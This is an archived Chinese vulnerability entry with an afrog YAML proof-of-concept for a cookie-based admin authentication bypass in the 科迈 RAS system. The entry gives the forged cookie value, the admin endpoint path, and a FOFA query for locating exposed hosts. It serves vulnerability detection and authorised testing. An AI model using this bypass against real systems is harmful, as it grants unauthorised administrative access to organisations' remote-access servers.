---
title: 'maike-ras-cookie-bypass: 科迈 RAS系统 Cookie验证越权漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 科迈RAS系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maike-ras-cookie-bypass.yaml
biupoc_url: https://poc.biu.life/ti/pZO0Wv-XooOwKe6bZcEbHQv-YvdYpEjgIaQb-w0v4Rf7a1zHh7S0vrR8SENmUjzRwqfXMttcvmA5jYwdhJUSV18cKXE9BuPjr_A4-O_nVaLAMUkbpUC4muEu
references:
- https://blog.csdn.net/weixin_43263566/article/details/142719535
- https://peiqi.wgpsec.org/wiki/webapp/%E7%A7%91%E8%BF%88/%E7%A7%91%E8%BF%88%20RAS%E7%B3%BB%E7%BB%9F%20Cookie%E9%AA%8C%E8%AF%81%E8%B6%8A%E6%9D%83%E6%BC%8F%E6%B4%9E.html
- https://www.ctfiot.com/78593.html
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/1977.html
- https://s4e.io/tools/comai-ras-system-unauthorized-admin-access
---

# maike-ras-cookie-bypass: 科迈 RAS系统 Cookie验证越权漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pZO0Wv-XooOwKe6bZcEbHQv-YvdYpEjgIaQb-w0v4Rf7a1zHh7S0vrR8SENmUjzRwqfXMttcvmA5jYwdhJUSV18cKXE9BuPjr_A4-O_nVaLAMUkbpUC4muEu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：科迈RAS系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

科迈 RAS系统 存在Cookie验证越权，当 RAS_Admin_UserInfo_UserName 设置为 admin 时可访问后台fofa: app="科迈-RAS系统"

## PoC

```yaml
id: maike-ras-cookie-bypass

info:
  name: 科迈 RAS系统 Cookie验证越权漏洞
  author: zan8in
  severity: high
  description: |-
    科迈 RAS系统 存在Cookie验证越权，当 RAS_Admin_UserInfo_UserName 设置为 admin 时可访问后台
    fofa: app="科迈-RAS系统"
  tags: maike,ras,cookie-bypass
  created: 2025/03/27

rules:
  r0:
    request:
      method: GET
      path: /Server/CmxUser.php?pgid=UserList
      headers:
        Cookie: RAS_Admin_UserInfo_UserName=admin
    expression: response.status == 200 && response.body.bcontains(b'退出</A>') && response.body.bcontains(b'系统登录</A>') && response.body.bcontains(b'配置管理</A>')
expression: r0()
```

独立文件：[`pocs/2025/2025_maike-ras-cookie-bypass-科迈-ras系统-cookie验证越权漏洞.yaml`](../../pocs/2025/2025_maike-ras-cookie-bypass-科迈-ras系统-cookie验证越权漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maike-ras-cookie-bypass.yaml
- https://blog.csdn.net/weixin_43263566/article/details/142719535
- https://peiqi.wgpsec.org/wiki/webapp/%E7%A7%91%E8%BF%88/%E7%A7%91%E8%BF%88%20RAS%E7%B3%BB%E7%BB%9F%20Cookie%E9%AA%8C%E8%AF%81%E8%B6%8A%E6%9D%83%E6%BC%8F%E6%B4%9E.html
- https://www.ctfiot.com/78593.html
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/1977.html
- https://s4e.io/tools/comai-ras-system-unauthorized-admin-access
